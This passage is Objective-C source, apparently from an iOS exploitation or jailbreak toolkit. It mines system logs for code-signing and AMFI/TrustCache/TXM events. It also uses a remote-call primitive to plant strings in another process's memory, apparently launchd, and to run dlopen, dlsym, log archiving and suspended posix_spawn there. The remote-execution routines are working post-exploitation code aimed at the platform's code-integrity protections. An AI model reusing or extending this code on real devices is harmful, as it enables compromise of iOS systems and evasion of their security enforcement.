        if (![msgS hasPrefix:@"<"]) {
            if ([procLow0 isEqualToString:@"kernel"] || [procLow0 containsString:@"kernel"]) {
                if (gKPTKernelMsgs && gKPTKernelMsgs.count < 40) {
                    NSString *es = [NSString stringWithFormat:@"[%@] %@", procS, [msgS substringToIndex:MIN(msgS.length, (NSUInteger)260)]];
                    if (![gKPTKernelMsgs containsObject:es]) [gKPTKernelMsgs addObject:es];
                }
            } else if ([procLow0 containsString:@"amfi"]) {
                if (gKPTAmfiProcMsgs && gKPTAmfiProcMsgs.count < 40) {
                    NSString *es = [NSString stringWithFormat:@"[%@] %@", procS, [msgS substringToIndex:MIN(msgS.length, (NSUInteger)260)]];
                    if (![gKPTAmfiProcMsgs containsObject:es]) [gKPTAmfiProcMsgs addObject:es];
                }
            }
        }
        if (sampleMsgs.count < 12) {
            NSString *sm = msgS.length > 300 ? [msgS substringToIndex:300] : msgS;
            [sampleMsgs addObject:[NSString stringWithFormat:@"[%@] %@", label, sm]];
        }
        NSString *low = msgS.lowercaseString;
        if ([low containsString:@"mdmprovisioningprofiletrust"] || [low containsString:@"fsevent about"] ||
            [low containsString:@"can't lookup uuid"] || [low containsString:@"nehelper"] ||
            [procS.lowercaseString isEqualToString:@"wifid"]) continue;
        BOOL kw = [low containsString:@"amfi"] || [low containsString:@"trustcache"] ||
                  [low containsString:@"coretrust"] || [low containsString:@"ctamfi"] ||
                  [low containsString:@"mobile_file_integrity"] || [low containsString:@"applemobilefileintegrity"] ||
                  [low containsString:@"code signature"] || [low containsString:@"codesigning"] ||
                  [low containsString:@"code-sign"] || [low containsString:@"cdhash"] || [low containsString:@"ebadexec"];
        if (!kw) {
            @try {
                if ([entry respondsToSelector:selSender]) {
                    id s = ((id (*)(id, SEL))objc_msgSend)(entry, selSender);
                    if ([s isKindOfClass:NSString.class]) sendS = s;
                }
            } @catch (...) {}
            NSString *pl = [procS stringByAppendingString:sendS].lowercaseString;
            if ([pl containsString:@"amfi"] || [pl containsString:@"integrity"]) kw = YES;
        }
        if (!kw) continue;
        NSString *mtrim = msgS.length > 1200 ? [msgS substringToIndex:1200] : msgS;
        if (![seenMsg containsObject:mtrim] && matches.count < 5000) {
            [seenMsg addObject:mtrim];
            [matches addObject:[NSString stringWithFormat:@"[%@] %@", procS.length ? procS : (sendS.length ? sendS : @"?"), mtrim]];
        }
    }
    *ioScannedTotal += scanned;
    [notes addObject:[NSString stringWithFormat:@"nextObj %@ enCls=%@ scanned=%lu nonEmpty=%lu composeFail=%lu matchAdd=%lu",
                      label, NSStringFromClass([enObj class]), (unsigned long)scanned, (unsigned long)nonEmpty, (unsigned long)composeFail, (unsigned long)(matches.count - matchStart)]];
}

static id KPXT_MakeStorePos(id store, id posFallback, NSDate *dateObj) {
    SEL sp = NSSelectorFromString(@"positionWithDate:");
    if (store && [store respondsToSelector:sp]) {
        KPXTArgSpec a[1] = {{0, dateObj, 0, 0}};
        id p = KPXT_InvokeArgs(store, sp, a, 1, NULL, NULL);
        if (p) return p;
    }
    return posFallback;
}

static NSEnumerator *KPXT_OpenStoreEnum(id store, SEL esel, id posObj, NSUInteger opts, NSPredicate *pred) {
    gKPTLastEnumFail = nil;
    if (!store || ![store respondsToSelector:esel]) return nil;
    NSMethodSignature *sg = [store methodSignatureForSelector:esel];
    if (!sg) return nil;
    NSUInteger n = [sg numberOfArguments];
    NSInvocation *inv = [NSInvocation invocationWithMethodSignature:sg];
    [inv setSelector:esel];
    [inv setTarget:store];
    NSString *selName = NSStringFromSelector(esel) ?: @"";
    uintptr_t eRaw = 0;
    for (NSUInteger i = 2; i < n; i++) {
        const char *t = KPXT_SkipQual([sg getArgumentTypeAtIndex:i]);
        NSString *lbl = KPXT_SelArgLabel(selName, i - 2);
        if (t[0] == '^') {
            void *pp = (void *)&eRaw;
            [inv setArgument:&pp atIndex:i];
        } else if (t[0] == '@') {
            id v = nil;
            if ([lbl containsString:@"position"]) v = posObj;
            else if ([lbl containsString:@"predicate"]) v = pred;
            [inv setArgument:&v atIndex:i];
        } else {
            NSUInteger iv = opts;
            [inv setArgument:&iv atIndex:i];
        }
    }
    @try { [inv invoke]; } @catch (NSException *ex) { gKPTLastEnumFail = [NSString stringWithFormat:@"exc: %@", ex.reason ?: @"?"]; return nil; }
    const char *rt = KPXT_SkipQual([sg methodReturnType]);
    if (rt[0] != '@') return nil;
    __unsafe_unretained id ro = nil;
    [inv getReturnValue:&ro];
    if (!ro && eRaw) {
        NSError *ne = (__bridge NSError *)(void *)eRaw;
        NSString *ds = [ne description];
        gKPTLastEnumFail = ds.length > 240 ? [ds substringToIndex:240] : ds;
    }
    return (NSEnumerator *)ro;
}

static void KPXT_TryEnumerateStoreObject(id store, NSString *label, id posDate, id posLatest,
                                         NSMutableArray *matches, NSMutableSet *seenMsg,
                                         NSMutableArray *sampleMsgs, NSMutableArray *notes, NSUInteger *ioTotalScanned) {
    NSMutableArray<NSString *> *sels = [NSMutableArray array];
    for (NSString *sn in @[@"entriesEnumeratorWithOptions:position:predicate:error:", @"_constrainedEntriesEnumeratorWithOptions:position:predicate:error:"]) {
        SEL s = NSSelectorFromString(sn);
        if ([store respondsToSelector:s]) [sels addObject:sn];
    }
    NSUInteger startMatches = matches.count;
    CFAbsoluteTime budgetEnd = CFAbsoluteTimeGetCurrent() + 12.0;
    NSDate *matEndD = gKPTMatrixEndDate ?: [NSDate date];
    NSDate *matStartD = gKPTMatrixStartDate ?: [NSDate dateWithTimeIntervalSinceNow:-120.0];
    id posMatEnd = KPXT_MakeStorePos(store, posDate, matEndD);
    id posMatStart = KPXT_MakeStorePos(store, posDate, matStartD);
    [notes addObject:[NSString stringWithFormat:@"matrix window dates start=%@ end=%@ posEnd=%p posStart=%p", matStartD, matEndD, posMatEnd, posMatStart]];
    for (NSString *sn in sels) {
        SEL esel = NSSelectorFromString(sn);
        NSArray *trySpecs = @[
            @[posMatEnd ?: [NSNull null], @1],
            @[posMatStart ?: [NSNull null], @0],
            @[posLatest ?: [NSNull null], @1],
        ];
        for (NSArray *ts in trySpecs) {
            if (CFAbsoluteTimeGetCurrent() > budgetEnd && matches.count > startMatches) break;
            id p0 = ts[0];
            id realP = [p0 isKindOfClass:NSNull.class] ? nil : p0;
            NSUInteger opts = [ts[1] unsignedIntegerValue];
            NSEnumerator *en = KPXT_OpenStoreEnum(store, esel, realP, opts, nil);
            if (!en) {
                [notes addObject:[NSString stringWithFormat:@"storeEnum %@ %@ opts=%lu pos=%p -> nil enum", label, sn, (unsigned long)opts, realP]];
                continue;
            }
            CFAbsoluteTime dl = MIN(budgetEnd, CFAbsoluteTimeGetCurrent() + 18.0);
            if (dl <= CFAbsoluteTimeGetCurrent()) dl = CFAbsoluteTimeGetCurrent() + 4.0;
            KPXT_RunNextObjEnumerator(en, "_convertEventProxyToEntry", dl, 1500000, [NSString stringWithFormat:@"%@|%@|opts%lu", label, sn, (unsigned long)opts], matches, seenMsg, sampleMsgs, notes, ioTotalScanned);
            if (matches.count > startMatches) return;
        }
    }
}

static NSString *KPXT_StrProp(id obj, SEL s) {
    if (!obj || ![obj respondsToSelector:s]) return nil;
    @try {
        id v = ((id (*)(id, SEL))objc_msgSend)(obj, s);
        return [v isKindOfClass:NSString.class] ? v : nil;
    } @catch (...) { return nil; }
}

static NSUInteger KPXT_RunPredEnum(id store, SEL esel, NSString *label, id posObj, NSUInteger opts,
                                   NSPredicate *pred, CFAbsoluteTime deadline, NSUInteger maxYield,
                                   int mode, NSMutableArray<NSString *> *outLines,
                                   NSMutableDictionary<NSString *, NSNumber *> *subCounts,
                                   NSMutableArray *notes, NSUInteger *ioTotalScanned) {
    if (!pred || !store || ![store respondsToSelector:esel]) return 0;
    gKPTLastEnumFail = nil;
    NSEnumerator *en = KPXT_OpenStoreEnum(store, esel, posObj, opts, pred);
    if (!en) {
        [notes addObject:[NSString stringWithFormat:@"predEnum %@ -> nil enum err=%@", label, gKPTLastEnumFail ?: @"none"]];
        return 0;
    }
    static id (*gConvFn)(id) = NULL;
    static BOOL convInit = NO;
    if (!convInit) { convInit = YES; void *sp = dlsym(RTLD_DEFAULT, "_convertEventProxyToEntry"); if (sp) gConvFn = (id (*)(id))sp; }

    SEL selNextObj = NSSelectorFromString(@"nextObject");
    SEL selEventMsg = NSSelectorFromString(@"eventMessage");
    SEL selCompMsg = NSSelectorFromString(@"composedMessage");
    SEL selProc = NSSelectorFromString(@"process");
    SEL selSender = NSSelectorFromString(@"sender");
    SEL selSub = NSSelectorFromString(@"subsystem");
    SEL selCat = NSSelectorFromString(@"category");

    NSUInteger yielded = 0, added = 0, winSkipped = 0;
    while (yielded < maxYield && outLines.count < 12000) {
        if ((yielded & 0x1F) == 0 && CFAbsoluteTimeGetCurrent() >= deadline) break;
        id entry = nil;
        @try { entry = ((id (*)(id, SEL))objc_msgSend)(en, selNextObj); }
        @catch (NSException *ex) {
            [notes addObject:[NSString stringWithFormat:@"predEnum %@ nextObject exc=%@", label, ex.reason ?: @"?"]];
            break;
        }
        if (!entry) break;
        yielded++;

        id infoObj = entry;
        NSString *evS = KPXT_StrProp(infoObj, selEventMsg);
        NSString *compS = KPXT_StrProp(infoObj, selCompMsg);
        NSString *msgS = (evS && [evS isKindOfClass:NSString.class] && evS.length) ? evS : compS;
        if ((!msgS || !msgS.length) && gConvFn && ![entry respondsToSelector:selEventMsg]) {
            @try {
                id conv = gConvFn(entry);
                if (conv) {
                    infoObj = conv;
                    evS = KPXT_StrProp(infoObj, selEventMsg);
                    compS = KPXT_StrProp(infoObj, selCompMsg);
                    msgS = (evS && [evS isKindOfClass:NSString.class] && evS.length) ? evS : compS;
                }
            } @catch (...) {}
        }
        if (![msgS isKindOfClass:NSString.class] || !msgS.length) continue;
        if (![compS isKindOfClass:NSString.class]) compS = @"";
        if (![evS isKindOfClass:NSString.class]) evS = @"";

        double tRef = CFAbsoluteTimeGetCurrent();
        SEL selDateProp = NSSelectorFromString(@"date");
        if ([infoObj respondsToSelector:selDateProp]) {
            @try {
                id dObj = ((id (*)(id, SEL))objc_msgSend)(infoObj, selDateProp);
                if ([dObj isKindOfClass:NSDate.class]) tRef = [(NSDate *)dObj timeIntervalSinceReferenceDate];
            } @catch (...) {}
        }

        if (gKPTWinMinTRef > 0 && (tRef < gKPTWinMinTRef || (gKPTWinMaxTRef > 0 && tRef > gKPTWinMaxTRef))) {
            winSkipped++;
            continue;
        }
        NSString *procS = KPXT_StrProp(infoObj, selProc) ?: @"";
        NSString *sendS = KPXT_StrProp(infoObj, selSender) ?: @"";
        NSString *subS = KPXT_StrProp(infoObj, selSub) ?: @"";
        NSString *low = evS.lowercaseString;
        NSString *compLow = compS.lowercaseString;
        NSString *procLow = procS.lowercaseString;
        NSString *sendLow = sendS.lowercaseString;
        NSString *subLow = subS.lowercaseString;

        if ([low containsString:@"fsevent about"] || [compLow containsString:@"fsevent about"] ||
            [low containsString:@"can't lookup uuid"] || [procLow isEqualToString:@"wifid"]) continue;

        NSString *skey = [NSString stringWithFormat:@"%@|%@|%@", subS.length ? subS : @"?", sendS.length ? sendS : @"?", procS.length ? procS : @"?"];
        subCounts[skey] = @([subCounts[skey] unsignedIntegerValue] + 1);

        BOOL isKernel = ([procLow containsString:@"kernel"] || [sendLow containsString:@"kernel"] || [subLow isEqualToString:@"com.apple.kernel"]);
        BOOL strongKw = NO;
        for (NSString *txt in @[low, compLow]) {
            if ([txt containsString:@"amfi"] || [txt containsString:@"trustcache"] || [txt containsString:@"trust cache"] ||
                [txt containsString:@"coretrust"] || [txt containsString:@"ctamfi"] ||
                [txt containsString:@"cdhash"] || [txt containsString:@"code signature"] ||
                [txt containsString:@"code-sign"] || [txt containsString:@"codesigning"] || [txt containsString:@"codesignature"] ||
                [txt containsString:@"ebadexec"] || [txt containsString:@"mobile_file_integrity"] ||
                [txt containsString:@"fileintegrity"] || [txt containsString:@"txm"] ||
                [txt containsString:@"constraint"] || [txt containsString:@"image4"] ||
                [subLow containsString:@"amfi"] || [subLow containsString:@"fileintegrity"]) {
                strongKw = YES;
                break;
            }
        }

        if (isKernel) {
            if (gKPTKernelAny && gKPTKernelAny.count < 25 && ![low containsString:@"<private>"]) {
                NSString *es = [NSString stringWithFormat:@"t=%.3f [%@|%@|%@] %@", tRef, procS, sendS, subS, [msgS substringToIndex:MIN(msgS.length, (NSUInteger)240)]];
                if (![gKPTKernelAny containsObject:es]) [gKPTKernelAny addObject:es];
            }
            if (strongKw && gKPTKernelMsgs && gKPTKernelMsgs.count < 80) {
                NSString *es = [NSString stringWithFormat:@"t=%.3f [%@|%@|%@] %@", tRef, procS, sendS, subS, [msgS substringToIndex:MIN(msgS.length, (NSUInteger)300)]];
                if (![gKPTKernelMsgs containsObject:es]) [gKPTKernelMsgs addObject:es];
            }
        }
        if (([procLow containsString:@"amfi"] || [sendLow containsString:@"amfi"]) && gKPTAmfiProcMsgs && gKPTAmfiProcMsgs.count < 30 && strongKw) {
            NSString *es = [NSString stringWithFormat:@"t=%.3f [%@|%@|%@] %@", tRef, procS, sendS, subS, [msgS substringToIndex:MIN(msgS.length, (NSUInteger)240)]];
            if (![gKPTAmfiProcMsgs containsObject:es]) [gKPTAmfiProcMsgs addObject:es];
        }

        BOOL keep = NO;
        if (mode == 3) {
            keep = YES;
        } else if (mode == 0) {
            keep = strongKw;
        } else {
            keep = strongKw || [low containsString:@"trust"] || [low containsString:@"signature"] ||
                   [low containsString:@"exec"] || [low containsString:@"spawn"] || [low containsString:@"mount"] ||
                   [low containsString:@"deny"] || [low containsString:@"violation"] || [low containsString:@"invalid"] ||
                   [low containsString:@"kill"];
        }
        if (!keep) continue;

        NSString *dispS = evS.length ? evS : compS;
        NSString *mtrim = [dispS substringToIndex:MIN(dispS.length, (NSUInteger)600)];
        NSString *fmtTail = @"";
        if (compS.length && evS.length && ![compS isEqualToString:evS]) {
            NSString *ct = [compS substringToIndex:MIN(compS.length, (NSUInteger)160)];
            fmtTail = [NSString stringWithFormat:@" {c: %@}", ct];
        }
        NSString *tagWho = procS.length ? procS : (sendS.length ? sendS : (subS.length ? subS : @"?"));
        NSString *line = [NSString stringWithFormat:@"t=%.6f [%@|%@] %@%@", tRef, tagWho, subS.length ? subS : sendS, mtrim, fmtTail];
        NSString *dkey = [NSString stringWithFormat:@"%.6f|%@|%@|%@", tRef, sendLow, evS, compS];
        if (!gKPTPredLineSeen || ![gKPTPredLineSeen containsObject:dkey]) {
            if (gKPTPredLineSeen) [gKPTPredLineSeen addObject:dkey];
            [outLines addObject:line];
            added++;
        }
    }

    *ioTotalScanned += yielded;
    [notes addObject:[NSString stringWithFormat:@"predRun %@ yielded=%lu winSkip=%lu added=%lu kMsgs=%lu kAny=%lu outLines=%lu",
                      label, (unsigned long)yielded, (unsigned long)winSkipped, (unsigned long)added, (unsigned long)gKPTKernelMsgs.count,
                      (unsigned long)gKPTKernelAny.count, (unsigned long)outLines.count]];
    return yielded;
}

static NSArray<NSString *> *KPXT_RunPredicatesOnStoreObj(id storeA, NSString *labelPrefix, NSMutableArray *notes, NSUInteger *ioTotalScanned, NSMutableDictionary **outSubCounts, NSMutableArray *outMatches) {
    if (!storeA) return @[];
    id posDate = nil, posLatest = nil;
    Class posClsL = NSClassFromString(@"OSLogPosition");
    if (posClsL) {
        SEL sIDate = NSSelectorFromString(@"initWithDate:");
        id pa = ((id (*)(id, SEL))objc_msgSend)(posClsL, @selector(alloc));
        posDate = KPXT_InvokeFlexible(pa, sIDate, [NSDate dateWithTimeIntervalSinceNow:-3600.0], NO, 0, 0, nil, NULL);
        SEL sIL = NSSelectorFromString(@"initWithTimeIntervalSinceLatestBoot:");
        if ([pa respondsToSelector:sIL]) {
            id pa2 = ((id (*)(id, SEL))objc_msgSend)(posClsL, @selector(alloc));
            posLatest = KPXT_InvokeFlexible(pa2, sIL, nil, NO, 0, 1800.0, nil, NULL);
        }
    }
    NSDate *twoHoursAgo = [NSDate dateWithTimeIntervalSinceNow:-7200.0];
    NSUInteger totalScanned = ioTotalScanned ? *ioTotalScanned : 0;
    NSMutableArray *matches = outMatches ?: [NSMutableArray array];
    NSMutableSet *seenMsg = [NSMutableSet set];
    NSMutableArray *sampleMsgs = [NSMutableArray array];
    gKPTPredLineSeen = [NSMutableSet set];
    gKPTKernelMsgs = [NSMutableArray array];
    gKPTKernelAny = [NSMutableArray array];
    gKPTAmfiProcMsgs = [NSMutableArray array];
    id spos = KPXT_MakeStorePos(storeA, posDate, twoHoursAgo);
    [notes addObject:[NSString stringWithFormat:@"[%@] store pos storePos=%d", labelPrefix, spos != nil]];
    NSMutableArray<NSString *> *amfiLines = [NSMutableArray array];
    NSMutableDictionary<NSString *, NSNumber *> *subCounts = [NSMutableDictionary dictionary];
    SEL eselPred = NSSelectorFromString(@"entriesEnumeratorWithOptions:position:predicate:error:");
    NSDate *matStartD = gKPTMatrixStartDate ?: [NSDate dateWithTimeIntervalSinceNow:-600.0];
    id posStartP = KPXT_MakeStorePos(storeA, spos ?: posDate, matStartD);
    id posUse = posStartP ?: spos ?: posDate;

    NSPredicate *p1 = nil, *pTXM = nil, *pMIS = nil, *pCS = nil;
    @try { p1 = [NSPredicate predicateWithFormat:@"subsystem CONTAINS[c] 'amfi' OR sender CONTAINS[c] 'amfi' OR subsystem CONTAINS[c] 'FileIntegrity' OR sender CONTAINS[c] 'FileIntegrity'"]; }
    @catch (NSException *ex) { [notes addObject:[NSString stringWithFormat:@"p1 make exc=%@", ex.reason ?: @"?"]]; }
    @try { pTXM = [NSPredicate predicateWithFormat:@"sender == 'kernel'"]; }
    @catch (NSException *ex) { [notes addObject:[NSString stringWithFormat:@"pTXM make exc=%@", ex.reason ?: @"?"]]; }
    @try { pMIS = [NSPredicate predicateWithFormat:@"subsystem CONTAINS[c] 'MobileFileIntegrity' OR (subsystem CONTAINS[c] 'mis' AND process CONTAINS[c] 'amfid')"]; }
    @catch (NSException *ex) { [notes addObject:[NSString stringWithFormat:@"pMIS make exc=%@", ex.reason ?: @"?"]]; }
    @try { pCS = [NSPredicate predicateWithFormat:@"composedMessage CONTAINS[c] 'CodeSignature' OR composedMessage CONTAINS[c] 'cmsBlob' OR composedMessage CONTAINS[c] 'TrustCache' OR composedMessage CONTAINS[c] 'cdhash'"]; }
    @catch (NSException *ex) { [notes addObject:[NSString stringWithFormat:@"pCS make exc=%@", ex.reason ?: @"?"]]; }

    id posFutP = KPXT_MakeStorePos(storeA, spos ?: posDate, [NSDate dateWithTimeIntervalSinceNow:60.0]);
    id posRevUse = posFutP ?: spos ?: posDate;
    (void)posUse;
    gKPTWinMinTRef = gKPTMatrixStartDate ? [gKPTMatrixStartDate timeIntervalSinceReferenceDate] - 3.0 : 0;
    gKPTWinMaxTRef = (gKPTMatrixEndDate ? [gKPTMatrixEndDate timeIntervalSinceReferenceDate] : CFAbsoluteTimeGetCurrent()) + 20.0;
    [notes addObject:[NSString stringWithFormat:@"winRef bounds min=%.3f max=%.3f", gKPTWinMinTRef, gKPTWinMaxTRef]];
    KPXT_RunPredEnum(storeA, eselPred, [labelPrefix stringByAppendingString:@"|p1-amfi-meta"], posRevUse, 1, p1, CFAbsoluteTimeGetCurrent() + 10.0, 5000, 3, amfiLines, subCounts, notes, &totalScanned);
    KPXT_RunPredEnum(storeA, eselPred, [labelPrefix stringByAppendingString:@"|pTXM-all"], posRevUse, 1, pTXM, CFAbsoluteTimeGetCurrent() + 7.0, 3000, 3, amfiLines, subCounts, notes, &totalScanned);
    KPXT_RunPredEnum(storeA, eselPred, [labelPrefix stringByAppendingString:@"|pMIS-sub"], posRevUse, 1, pMIS, CFAbsoluteTimeGetCurrent() + 8.0, 4000, 3, amfiLines, subCounts, notes, &totalScanned);
    (void)pCS;
    if (amfiLines.count == 0) {
        KPXT_TryEnumerateStoreObject(storeA, [labelPrefix stringByAppendingString:@"|fallback"], spos ?: posDate, posLatest, matches, seenMsg, sampleMsgs, notes, &totalScanned);
    }
    (void)matches; (void)outMatches;
    gKPTPredLines = amfiLines;
    if (ioTotalScanned) *ioTotalScanned = totalScanned;
    if (outSubCounts) *outSubCounts = subCounts;
    return amfiLines;
}

static NSString *KPXT_LdRunOfficialOSLogArchive(KPXTLd *ctx, NSString *destDir, NSMutableString *ioRep) {
    if (!ctx || !ctx->s || !ctx->s->havePending) return nil;
    NSFileManager *fm = NSFileManager.defaultManager;
    [fm removeItemAtPath:destDir error:nil];
    [fm createDirectoryAtPath:destDir withIntermediateDirectories:YES attributes:@{NSFilePosixPermissions: @(0755)} error:nil];
    chmod(destDir.fileSystemRepresentation, 0755);

    uint64_t dlopenFn = KPXT_LdFn(ctx, "dlopen");
    uint64_t dlsymFn = KPXT_LdFn(ctx, "dlsym");
    if (!dlopenFn || !dlsymFn) {
        [ioRep appendFormat:@"osca: missing dlopen/dlsym in ld ctx\n"];
        return nil;
    }
    uint64_t pPath = ctx->bufBase + 0x10000;
    uint64_t sPath = ctx->bufBase + 0x11000;
    const char *lsPath = "/System/Library/PrivateFrameworks/LoggingSupport.framework/LoggingSupport";
    uint64_t handle = 0;
    if (KPRPlantString(ctx->s, ctx->setjmpFn, pPath, lsPath, ioRep, "osca.ls_path")) {
        uint64_t a[2] = { pPath, 2 };
        uint64_t r = 0;
        if (KPRSessionCall(ctx->s, dlopenFn, a, 2, NULL, 0, 30000, &r, ioRep, "osca.dlopen")) {
            handle = r;
        }
    }
    [ioRep appendFormat:@"osca launchd dlopen LoggingSupport handle=0x%llx pending=%d\n", (unsigned long long)handle, ctx->s->havePending];
    if (!handle || !ctx->s->havePending) return nil;

    uint64_t oscaFn = 0, flushFn = 0;
    if (KPRPlantString(ctx->s, ctx->setjmpFn, sPath, "OSLogCreateArchive", ioRep, "osca.sym1")) {
        uint64_t a[2] = { handle, sPath }, r = 0;
        if (KPRSessionCall(ctx->s, dlsymFn, a, 2, NULL, 0, 15000, &r, ioRep, "osca.dlsym1")) oscaFn = r & 0x7fffffffffULL;
    }
    if (ctx->s->havePending && KPRPlantString(ctx->s, ctx->setjmpFn, sPath, "OSLogFlushBuffers", ioRep, "osca.sym2")) {
        uint64_t a[2] = { handle, sPath }, r = 0;
        if (KPRSessionCall(ctx->s, dlsymFn, a, 2, NULL, 0, 15000, &r, ioRep, "osca.dlsym2")) flushFn = r & 0x7fffffffffULL;
    }
    [ioRep appendFormat:@"osca dlsym OSLogCreateArchive=0x%llx flushFn=0x%llx pending=%d\n",
     (unsigned long long)oscaFn, (unsigned long long)flushFn, ctx->s->havePending];

    if (flushFn && ctx->s->havePending) {
        uint64_t fr = 0;
        BOOL fok = KPRSessionCall(ctx->s, flushFn, NULL, 0, NULL, 0, 10000, &fr, ioRep, "osca.flush");
        [ioRep appendFormat:@"osca OSLogFlushBuffers ok=%d ret=%llu pending=%d\n", fok, (unsigned long long)fr, ctx->s->havePending];
    }

    uint64_t ret = ~0ULL;
    BOOL cok = NO;
    if (oscaFn && ctx->s->havePending) {
        BOOL pp = KPRPlantString(ctx->s, ctx->setjmpFn, pPath, destDir.UTF8String, ioRep, "osca.dest");
        if (pp && ctx->s->havePending) {
            uint64_t a[5] = { pPath, 0, 0, 1, 0 };
            cok = KPRSessionCall(ctx->s, oscaFn, a, 5, NULL, 0, 60000, &ret, ioRep, "osca.create");
        }
    }
    NSString *arcPath = [destDir stringByAppendingPathComponent:@"system_logs.logarchive"];
    NSString *ipPath = [arcPath stringByAppendingPathComponent:@"Info.plist"];
    BOOL ipEx = [fm fileExistsAtPath:ipPath];
    unsigned long long ipSz = ipEx ? [(NSNumber *)[[fm attributesOfItemAtPath:ipPath error:nil] objectForKey:NSFileSize] unsignedLongLongValue] : 0;
    [ioRep appendFormat:@"osca OSLogCreateArchive callOk=%d rawRet=0x%llx (%lld) pending=%d archiveInfoPlistExists=%d size=%llu path=%@\n",
     cok, (unsigned long long)ret, (long long)ret, ctx->s->havePending, ipEx, ipSz, arcPath];
    return ipEx ? arcPath : nil;
}

static void KPXT_RunSuspendedSpawnInLd(KPRSession *ls, int64_t fnAdjust, uint64_t workBase,
                                       NSString *execPath, int launchType,
                                       KPRSpawnResult *outSr, NSMutableString *ioLog) {
    if (!outSr) return;
    KPRSpawnResult sr = (KPRSpawnResult){0};
    sr.spawnRet = -999;
    *outSr = sr;
    if (!ls || !ls->havePending || !execPath.length) return;

    uint64_t setjmpFn = KPRTargetFn(KPRFnAddr("setjmp"), fnAdjust);
    if (!setjmpFn) setjmpFn = KPRTargetFn(KPRFnAddr("_setjmp"), fnAdjust);
    uint64_t memsetFn = KPRTargetFn(KPRFnAddr("memset"), fnAdjust);
    uint64_t openFn = KPRTargetFn(KPRFnAddr("open"), fnAdjust);
    uint64_t writeFn = KPRTargetFn(KPRFnAddr("write"), fnAdjust);
    uint64_t closeFn = KPRTargetFn(KPRFnAddr("close"), fnAdjust);
    uint64_t spawnFn = KPRTargetFn(KPRFnAddr("posix_spawn"), fnAdjust);
    uint64_t attrInitFn = KPRTargetFn(KPRFnAddr("posix_spawnattr_init"), fnAdjust);
    uint64_t attrFlagsFn = KPRTargetFn(KPRFnAddr("posix_spawnattr_setflags"), fnAdjust);
    uint64_t setLtFn = KPRTargetFn(KPRFnAddr("posix_spawnattr_set_launch_type_np"), fnAdjust);
    uint64_t attrDestFn = KPRTargetFn(KPRFnAddr("posix_spawnattr_destroy"), fnAdjust);
    uint64_t killFn = KPRTargetFn(KPRFnAddr("kill"), fnAdjust);
    uint64_t waitpidFn = KPRTargetFn(KPRFnAddr("waitpid"), fnAdjust);

    if (!setjmpFn || !memsetFn || !openFn || !writeFn || !closeFn || !spawnFn || !attrInitFn || !attrFlagsFn) {
        [ioLog appendString:@"[suspSpawn] missing base fns\n"];
        return;
    }

    uint64_t pidOutAddr = workBase + 0x7000;
    uint64_t argvAddr = workBase + 0x7080;
    uint64_t attrVarAddr = workBase + 0x7100;
    uint64_t envpAddr = workBase + 0x7120;
    uint64_t execPathAddr = workBase + 0x8000;

    uint64_t zr = 0;
    uint64_t za[3] = { workBase + 0x7000, 0, 0x200 };
    KPRSessionCall(ls, memsetFn, za, 3, NULL, 0, 5000, &zr, ioLog, "ss.zero");

    if (!KPRPlantString(ls, setjmpFn, execPathAddr, execPath.UTF8String, ioLog, "ss.execPath")) return;
    uint64_t av[3] = { execPathAddr, 0, 0 };
    if (!KPRPlantBytes(ls, setjmpFn, argvAddr, av, sizeof(av), ioLog, "ss.argv")) return;

    uint64_t ia[1] = { attrVarAddr }, ir = 0;
    BOOL iok = KPRSessionCall(ls, attrInitFn, ia, 1, NULL, 0, 5000, &ir, ioLog, "ss.attr_init");
    if (!iok || !ls->havePending) return;

    if (launchType >= 0 && setLtFn) {
        uint64_t lta[2] = { attrVarAddr, (uint64_t)(uint32_t)launchType }, ltr = 0;
        KPRSessionCall(ls, setLtFn, lta, 2, NULL, 0, 5000, &ltr, ioLog, "ss.set_lt");
    }
    uint64_t sfa[2] = { attrVarAddr, 0x80 }, sfr = 0;
    KPRSessionCall(ls, attrFlagsFn, sfa, 2, NULL, 0, 5000, &sfr, ioLog, "ss.set_flags_susp");

    uint64_t spArgs[6] = { pidOutAddr, execPathAddr, 0, attrVarAddr, argvAddr, envpAddr };
    uint64_t spRaw = 0;
    BOOL called = KPRSessionCall(ls, spawnFn, spArgs, 6, NULL, 0, 12000, &spRaw, ioLog, "ss.posix_spawn");
    outSr->called = called;
    outSr->spawnRet = called ? KPRRetInt32(spRaw) : -999;

    if (called && ls->havePending) {
        NSString *localPidPath = [NSString stringWithFormat:@"%@/txm_ss_pid_%u.bin", KPXT4DocumentsDir(), (unsigned)arc4random()];
        uint64_t pidFileAddr = workBase + 0x9200;
        uint32_t childPid32 = 0;
        if (KPRPlantString(ls, setjmpFn, pidFileAddr, localPidPath.UTF8String, ioLog, "ss.pidpath")) {
            if (KPRReadRemoteU32ViaFile(ls, openFn, writeFn, closeFn, pidOutAddr, pidFileAddr, localPidPath, &childPid32, ioLog, "ss.rpid")) {
                [ioLog appendFormat:@"[suspSpawn] readPid ok value=%u\n", childPid32];
            } else {
                [ioLog appendString:@"[suspSpawn] readPid failed\n"];
            }
        }
        outSr->childPid = (pid_t)(int32_t)childPid32;
        unlink(localPidPath.fileSystemRepresentation);
        if (outSr->childPid > 0 && ls->havePending && killFn) {
            uint64_t ka[2] = { (uint64_t)(uint32_t)outSr->childPid, 9 }, kr = 0;
            BOOL kok = KPRSessionCall(ls, killFn, ka, 2, NULL, 0, 5000, &kr, ioLog, "ss.kill9");
            [ioLog appendFormat:@"[suspSpawn] kill9 pid=%d ok=%d ret=%d\n", outSr->childPid, kok, KPRRetInt32(kr)];
        }
        if (outSr->childPid > 0 && ls->havePending && waitpidFn) {
            uint64_t wa[3] = { (uint64_t)(uint32_t)outSr->childPid, 0, 0 }, wr = 0;
            KPRSessionCall(ls, waitpidFn, wa, 3, NULL, 0, 5000, &wr, ioLog, "ss.waitpid");
        }
        outSr->haveWait = YES;
        outSr->waitStatus = 0;
    }
    if (ls->havePending && attrDestFn) {
        uint64_t da[1] = { attrVarAddr }, dr = 0;
        KPRSessionCall(ls, attrDestFn, da, 1, NULL, 0, 5000, &dr, ioLog, "ss.attr_destroy");
    }
}

static NSString *KPXT7RunOSLogPostBlock(NSString *docsDir) {
    NSMutableString *report = [[NSMutableString alloc] init];
    KPXT4SetDurableStage(@"v720_oslog_decode_begin");

    void *hOS = dlopen("/System/Library/Frameworks/OSLog.framework/OSLog", RTLD_NOW | RTLD_GLOBAL);
    void *hLS = dlopen("/System/Library/PrivateFrameworks/LoggingSupport.framework/LoggingSupport", RTLD_NOW | RTLD_GLOBAL);

    Class storeCls = NSClassFromString(@"OSLogStore");
    Class evStoreCls = NSClassFromString(@"OSLogEventStore");
    Class posCls = NSClassFromString(@"OSLogPosition");
